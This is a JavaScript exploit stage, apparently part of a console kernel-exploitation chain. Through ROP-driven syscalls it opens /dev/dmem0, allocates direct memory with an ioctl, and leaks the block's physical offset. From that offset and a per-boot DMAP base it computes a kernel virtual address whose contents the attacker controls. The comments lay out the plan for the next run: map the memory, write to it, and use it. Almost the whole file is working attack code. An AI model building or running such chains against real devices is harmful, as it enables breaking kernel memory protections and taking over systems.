// Linchpin build, run 1/2: allocate DMEM and report its physOffset, so run 2 can hardcode it
// into mmap (the ROP model can't source mmap's offset arg from the ioctl's output buffer).
//
// Plan: DMAP_base recovered this boot = 0xffffd89d00000000 (dce_f12class.js). The comm-area
// analysis (finding6-beta §3) proves the kernel DMAP covers GPU-aperture physical memory
// (it forms DMAP(phys(comm)) for a GPU VA). DMEM is the same class of GPU phys, so
// DMAP_base + physOffset is a controlled-content kernel VA once we CPU-map + write the DMEM.
// This run just nails physOffset (and confirms alloc works unprivileged, already proven in F1).
//
// IMPORTANT: DMAP_base is per-boot. If the console was rebooted since the dce_f12class run,
// re-run dce_f12class.js first and update DMAP_BASE below. Non-destructive. Lint: ./lint.sh.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const DMEM_ALLOC_MAIN = 0xc0288011n;
// O_RDWR, O_NONBLOCK, AF_INET, SOCK_DGRAM are core.js globals.
const PORT = 0x3039;
const DMAP_BASE = 0xffffd89d00000000n; // this-boot value from dce_f12class.js
const DMAP_OBSERVED_CEIL = 0x4141f480n + 0x400000000n; // F12 saw DMAP ptrs up to ~base+17GiB
const ALLOC_LEN = 0x10000n; // 64 KiB
const SEARCH_END = 0x5000000000n;

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '12': 'ENOMEM', '13': 'EACCES', '22': 'EINVAL', '35': 'EAGAIN', '0x23': 'EDOOFUS?' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // alloc struct (0x28): +0 searchStart(OUT phys) +8 searchEnd +0x10 len +0x18 align +0x20 memType +0x24 container
  const ab = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x00, 0n);          // searchStart = 0
  write64(ab + 0x08, SEARCH_END);
  write64(ab + 0x10, ALLOC_LEN);
  write64(ab + 0x18, ALLOC_LEN);   // align = 64 KiB
  write32(ab + 0x20, 0);           // memType 0 = WB_ONION (CPU write-back cached)

  // errno carrier
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  const dopen = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_MAIN, ab]);
  dopen.forward = [{ to: alloc, arg: 0 }];

  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  csock.forward = [{ to: cbind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 dopen,2 alloc,3 errno_ptr,4 csock,5 cbind,6 csend,7 crecv
  st = { dopen: 1, alloc: 2, csock: 4, cbind: 5, crecv: 7, ab_off: ab - backing, scratch_off: scratch - backing };
  return [dopen, alloc, errcall, csock, cbind, csend, crecv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('DMP', 'state missing'); flush_beacons(); return; }
  const dfd = res32(st.dopen), ar = res32(st.alloc);
  const carrier_ok = res32(st.csock) >= 0 && res32(st.cbind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  const P = stage_view.getBigUint64(st.ab_off, true);

  beacon('DMP', `dmem_fd=${dfd} alloc_ret=${ar} physOffset=0x${P.toString(16)} errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  if (ar !== 0 || P === 0n) {
    beacon('DMP', `VERDICT alloc failed (ret=${ar}, errno=${carrier_ok ? errname(errno_val) : '?'}). Retry params.`);
    flush_beacons();
    return;
  }
  const kva = DMAP_BASE + P;
  const inCovered = P <= DMAP_OBSERVED_CEIL;
  beacon('DMP', `candidate kernelVA(DMEM) = DMAP_base + physOffset = 0x${kva.toString(16)} | P_in_F12_observed_span=${inCovered ? 1 : 0}`);
  beacon('DMP', `VERDICT physOffset=0x${P.toString(16)} captured. NEXT run 2: mmap(0,0x${ALLOC_LEN.toString(16)},0x3,MAP_SHARED,dmem_fd,0x${P.toString(16)}), write marker, read back (confirms CPU-writable) => controlled-content kernelVA 0x${kva.toString(16)}. ${inCovered ? '' : 'P beyond F12-observed span, but comm-area analysis says GPU phys IS DMAP-covered.'}`);
  flush_beacons();
}
